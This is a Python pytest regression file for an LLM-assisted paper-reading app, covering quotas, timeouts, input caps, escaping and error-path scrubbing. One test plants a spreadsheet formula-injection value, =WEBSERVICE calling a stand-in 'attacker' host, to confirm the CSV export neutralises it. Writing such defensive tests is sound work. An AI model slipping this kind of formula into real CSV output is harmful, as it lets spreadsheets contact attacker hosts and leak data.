"""审查回归（第二轮 · 输入面与外部调用）：LLM 审计旁路化、每日额度生效、连接超时分离、
问题 / 选文 / 订阅长度与数量上限、CSV 公式注入、翻译停止窗口、简报缓存有界与回填单飞、
TikZ 反斜杠转义、JSON 列容错、推荐刷新单飞、错误信息路径脱敏。

数据目录是 conftest 的会话隔离目录；本文件自建的行用完即清。全程离线（LLM 一律打桩）。
"""
from __future__ import annotations

import sqlite3
import threading
import time
import uuid

import httpx
import pytest

from app import db


class _Resp:
    def __init__(self, status: int = 200):
        self.status_code = status

    def raise_for_status(self):
        if self.status_code >= 400:
            raise httpx.HTTPStatusError(f"{self.status_code}", request=None, response=None)

    def json(self):
        return {"choices": [{"message": {"content": "pong"}}], "usage": {"prompt_tokens": 3}}


@pytest.fixture()
def client():
    from fastapi.testclient import TestClient

    from app.main import app
    return TestClient(app)


# ---------- LLM 客户端 ----------

def test_audit_write_failure_does_not_discard_a_successful_answer(monkeypatch):
    """此前成功路径的 log_qa 写在 try 里：库锁时一次成功的 LLM 调用被当成失败、答案丢弃。"""
    from app.llm import client as llm

    monkeypatch.setattr(llm, "_endpoint", lambda: ("stub", "k", "stub"))
    monkeypatch.setattr(llm.time, "sleep", lambda s: None)

    def audit_down(**kw):
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr(llm.db, "log_qa", audit_down)
    monkeypatch.setattr(llm.httpx, "post", lambda url, **kw: _Resp(200))
    res = llm.chat([{"role": "user", "content": "ping"}], module="t")
    assert res["text"] == "pong" and not res.get("error"), "审计写不进去不得丢掉已经拿到的答案"

    # 失败路径同理：审计抛错不得击穿「LLM 故障一律降级」的约定
    def down(url, **kw):
        raise httpx.ConnectError("refused")

    monkeypatch.setattr(llm.httpx, "post", down)
    res2 = llm.chat([{"role": "user", "content": "ping"}], module="t")
    assert not res2["text"] and "refused" in res2["error"], "降级结果照常带回失败原因"


def test_daily_llm_limit_is_enforced_and_pings_do_not_consume_it(monkeypatch):
    """DAILY_LLM_LIMIT 此前只展示、从不生效。探测只查不占：否则端点一抖额度就被探测吃光。"""
    from app.llm import client as llm

    monkeypatch.setattr(llm, "_endpoint", lambda: ("stub", "k", "stub"))
    monkeypatch.setattr(llm.settings, "daily_llm_limit", 2)
    monkeypatch.setattr(llm, "_daily", {"day": "", "count": 0})
    monkeypatch.setattr(llm.db, "log_qa", lambda **kw: None)
    posts: list = []
    monkeypatch.setattr(llm.httpx, "post", lambda url, **kw: (posts.append(url), _Resp(200))[1])

    assert llm.chat([{"role": "user", "content": "1"}], module="t")["text"] == "pong"
    assert llm.chat([{"role": "user", "content": "2"}], module="t")["text"] == "pong"
    third = llm.chat([{"role": "user", "content": "3"}], module="t")
    assert third["text"] == "" and third["error"] == "daily_llm_limit_exceeded"
    assert len(posts) == 2, "额度用尽后不得再发请求"

    ping = llm.chat([{"role": "user", "content": "ping"}], max_tokens=1, audit=False)
    assert ping["error"] == "daily_llm_limit_exceeded", "额度用尽时探测应如实失败（侧栏显示不可用）"
    assert len(posts) == 2 and llm.daily_usage()["used"] == 2, "探测只查不占额度"

    closed: list[dict] = []
    assert list(llm.stream_chat([{"role": "user", "content": "x"}], module="t",
                                on_close=closed.append)) == []
    assert closed == [{"done": False, "reason": "daily_llm_limit_exceeded"}]

    # 0 = 不限；跨天清零
    monkeypatch.setattr(llm.settings, "daily_llm_limit", 0)
    assert llm.chat([{"role": "user", "content": "4"}], module="t")["text"] == "pong"
    monkeypatch.setattr(llm.settings, "daily_llm_limit", 2)
    monkeypatch.setattr(llm, "_daily", {"day": "1999-01-01", "count": 99})
    assert llm.chat([{"role": "user", "content": "5"}], module="t")["text"] == "pong", "新的一天额度重置"


def test_llm_timeouts_separate_connect_from_read(monkeypatch):
    """此前传单个浮点数：连接超时 = 读超时（120s），端点黑洞时每次尝试先在 connect 上挂两分钟。"""
    from app.llm import client as llm

    monkeypatch.setattr(llm, "_endpoint", lambda: ("stub", "k", "stub"))
    monkeypatch.setattr(llm.db, "log_qa", lambda **kw: None)
    seen: list = []
    monkeypatch.setattr(llm.httpx, "post", lambda url, **kw: (seen.append(kw["timeout"]), _Resp(200))[1])
    llm.chat([{"role": "user", "content": "ping"}], module="t")
    llm.chat([{"role": "user", "content": "ping"}], module="t", timeout=8)
    assert isinstance(seen[0], httpx.Timeout)
    assert (seen[0].connect, seen[0].read) == (10.0, 120.0)
    assert (seen[1].connect, seen[1].read) == (10.0, 8.0), "读超时跟随调用方，连接超时恒短"


# ---------- 输入上限 ----------

def test_chat_question_is_capped(client):
    r = client.post("/api/chat", json={"question": "x" * 8001, "paper_ids": []})
    assert r.status_code == 422
    r = client.post("/api/chat", json={"question": "x" * 8000, "paper_ids": []})
    assert r.status_code != 422, "恰好到上限的问题照常受理"


def test_insight_bodies_cap_paper_ids(client):
    for path in ("/api/ideas", "/api/graph/summary", "/api/copilot/writing"):
        body = {"paper_ids": [f"p{i}" for i in range(65)]}
        if path.endswith("writing"):
            body["idea"] = "idea"
        r = client.post(path, json=body)
        assert r.status_code == 422, f"{path}：65 篇应被 422 挡在 worker 启动之前（实际 {r.status_code}）"


def test_audit_question_is_truncated_at_storage():
    from app.db import records

    before = db.query("SELECT COUNT(*) c FROM qa_logs")[0]["c"]
    records.log_qa(module="s2cap", question="q" * 5000, guardrail="s2_marker")
    row = db.query("SELECT question FROM qa_logs WHERE guardrail='s2_marker' ORDER BY id DESC LIMIT 1")[0]
    try:
        assert len(row["question"]) == 2000
    finally:
        with db.tx() as c:
            c.execute("DELETE FROM qa_logs WHERE guardrail='s2_marker'")
    assert db.query("SELECT COUNT(*) c FROM qa_logs")[0]["c"] == before


def test_tracking_subscription_lengths_and_total_are_capped(client):
    long_value = client.post("/api/tracking/subscriptions", json={"name": "n", "value": "x" * 201})
    assert long_value.status_code == 422
    ids = [f"ts_s2{uuid.uuid4().hex[:10]}" for _ in range(50)]
    with db.tx() as c:
        c.executemany("INSERT INTO tracking_subscriptions(id,name,query_type,value,created_at) "
                      "VALUES(?,?,?,?,?)", [(i, "n", "keyword", "v", time.time()) for i in ids])
    try:
        r = client.post("/api/tracking/subscriptions", json={"name": "n", "value": "overflow"})
        assert r.status_code == 413 and "50" in r.json()["detail"]
    finally:
        with db.tx() as c:
            c.executemany("DELETE FROM tracking_subscriptions WHERE id=?", [(i,) for i in ids])


# ---------- CSV 公式注入（术语表导出） ----------

def test_terminology_export_neutralizes_formula_cells(client):
    term = "=WEBSERVICE(\"http://attacker/\")"
    db.upsert_terminology(term, "攻击载荷", "manual")
    db.upsert_terminology("-5", "负数术语", "manual")
    try:
        text = client.get("/api/terminology/export").text
        import csv
        import io

        rows = list(csv.reader(io.StringIO(text)))
        atk = next(r for r in rows if "攻击载荷" in r)
        assert atk[0].startswith("'=WEBSERVICE"), atk           # 前缀单引号：Excel 不再当公式
        neg = next(r for r in rows if "负数术语" in r)
        assert neg[0] == "-5", neg                               # 纯数值不转义
    finally:
        db.delete_terminology(term)
        db.delete_terminology("-5")


# ---------- 翻译：停止后不再把整批送进 LLM ----------

def test_translate_stop_takes_effect_within_the_submission_window(monkeypatch):
    from app import translate

    pid = f"p_s2tr{uuid.uuid4().hex[:8]}"
    n = 40
    docir = {"meta": {"title": "T"}, "blocks": [
        {"id": f"b{i}", "type": "paragraph", "text": f"Paragraph number {i} about encoders.",
         "page": 0, "section_path": "1"} for i in range(n)]}
    monkeypatch.setattr(translate, "load_blocks", lambda _pid: docir)
    calls: list[int] = []
    lock = threading.Lock()
    stop = threading.Event()

    def stub(msgs, **kw):
        with lock:
            calls.append(1)
        stop.set()                      # 第一个块刚开工用户就点了停止
        return {"text": "译文", "model": "stub"}

    monkeypatch.setattr(translate.llm, "chat", stub)
    try:
        stats = translate.translate_blocks(pid, [b["id"] for b in docir["blocks"]],
                                           should_stop=stop.is_set)
        window = translate._TRANSLATE_WORKERS * 2
        assert len(calls) <= window + translate._TRANSLATE_WORKERS, \
            f"停止后仍有 {len(calls)} 次调用（提交窗口 {window}）——整批 {n} 块不应全部跑完"
        assert stats["done"] < n
    finally:
        with db.tx() as c:
            c.execute("DELETE FROM translations WHERE paper_id=?", (pid,))


# ---------- 简报缓存：有界 + judge 回填单飞 ----------

def test_brief_cache_is_bounded(monkeypatch):
    from app.memory import briefing

    monkeypatch.setattr(briefing, "_BRIEF_CACHE", {})
    monkeypatch.setattr(briefing.llm, "available", lambda: False)
    monkeypatch.setattr(briefing, "build_brief", lambda **kw: {"items": [{"x": 1}], "past_hypotheses": []})
    for i in range(briefing._BRIEF_CACHE_MAX * 2):
        briefing.cached_brief(conversation_id=f"c{i}", user_id="local")
    assert len(briefing._BRIEF_CACHE) <= briefing._BRIEF_CACHE_MAX


def test_brief_judge_refresh_is_single_flight(monkeypatch):
    from app.memory import briefing

    monkeypatch.setattr(briefing, "_BRIEF_CACHE", {})
    monkeypatch.setattr(briefing, "_brief_refreshing", set())
    monkeypatch.setattr(briefing.llm, "available", lambda: True)
    monkeypatch.setattr(briefing, "build_brief", lambda **kw: {"items": [{"x": 1}], "past_hypotheses": []})
    started: list[str] = []
    release = threading.Event()

    def slow_refresh(key, conv, user):
        started.append(key)
        release.wait(5)

    monkeypatch.setattr(briefing, "_refresh_with_judge", slow_refresh)
    try:
        briefing.cached_brief(conversation_id="c1", user_id="local")
        key = next(iter(briefing._BRIEF_CACHE))
        briefing._BRIEF_CACHE.pop(key)                       # 缓存失效（如新记忆写入前的瞬态）
        briefing.cached_brief(conversation_id="c1", user_id="local")
        briefing.cached_brief(conversation_id="c1", user_id="local")
        deadline = time.time() + 2
        while not started and time.time() < deadline:
            time.sleep(0.01)
        time.sleep(0.1)
        assert len(started) == 1, "同一 key 的 judge 回填只允许一条线程"
    finally:
        release.set()


# ---------- TikZ：反斜杠转义 ----------

def test_tikz_label_escapes_backslash_tilde_caret():
    from app.agents.diagram import render_tikz

    class N:
        def __init__(self, i, l):
            self.id, self.label = i, l

    import types

    spec = types.SimpleNamespace(nodes=[N("a", r"\input{x} 50% a_b ~x^y")], edges=[])

    out = render_tikz(spec)
    label = next(l for l in out.splitlines() if "textbackslash" in l)
    assert "\\textbackslash{}input\\{x\\} 50\\% a\\_b \\textasciitilde{}x\\textasciicircum{}y" in label
    assert "\t" not in out and "\x00" not in out


# ---------- JSON 列容错 ----------

def test_corrupt_json_columns_do_not_break_read_endpoints(client):
    from app import threads_store

    jid = f"job_s2{uuid.uuid4().hex[:10]}"
    with db.tx() as c:
        c.execute("INSERT INTO jobs(id,kind,status,payload,created_at,updated_at) VALUES(?,?,?,?,?,?)",
                  (jid, "parse", "error", '{"stage": "parse", "det', time.time(), time.time()))
    try:
        job = client.get(f"/api/jobs/{jid}").json()
        assert job["status"] == "error" and job["payload"] == {}
    finally:
        with db.tx() as c:
            c.execute("DELETE FROM jobs WHERE id=?", (jid,))
    row = {"thread_id": "t", "paper_ids_json": "[p1, p2"}
    assert threads_store._decode(row)["paper_ids"] == []
    assert threads_store._decode({"thread_id": "t", "paper_ids_json": '["p1"]'})["paper_ids"] == ["p1"]


# ---------- 推荐刷新单飞 ----------

def test_recommendation_refresh_is_single_flight(monkeypatch):
    from app.agents import recommend
    from app.api_routes import recommend_routes

    entered, release = threading.Event(), threading.Event()

    def slow_generate(user_id, limit):
        entered.set()
        release.wait(5)
        return {"recommendations": []}

    monkeypatch.setattr(recommend, "generate", slow_generate)
    monkeypatch.setattr(recommend, "list_for", lambda uid: [{"id": "cached"}])
    out: dict = {}

    def first():
        out["first"] = recommend_routes.get_recommendations("u_s2", 5, refresh=True)

    t = threading.Thread(target=first, daemon=True)
    t.start()
    assert entered.wait(2)
    try:
        second = recommend_routes.get_recommendations("u_s2", 5, refresh=True)
        assert "refresh_in_progress" in second.get("note", "")
        assert second["recommendations"] == [{"id": "cached"}], "并发刷新先返回现有推荐"
    finally:
        release.set()
        t.join(2)
    assert out["first"] == {"user_id": "u_s2", "recommendations": [{"id": "cached"}]}
    assert "u_s2" not in recommend_routes._refreshing, "刷新结束后必须释放单飞标记"


# ---------- 错误信息路径脱敏 ----------

def test_job_message_scrubs_server_paths():
    from app.config import DATA_DIR, ROOT

    jid = db.create_job("parse")
    try:
        db.update_job(jid, status="error",
                      message=f"MinerU failed: output dir {DATA_DIR / 'parsing' / 'p_x'} (code 1); "
                              f"script {ROOT / 'api' / 'x.py'} missing")
        msg = db.get_job(jid)["message"]
        assert str(DATA_DIR) not in msg and str(ROOT) not in msg
        assert "<data>" in msg and "<root>" in msg and "MinerU failed" in msg
    finally:
        with db.tx() as c:
            c.execute("DELETE FROM jobs WHERE id=?", (jid,))
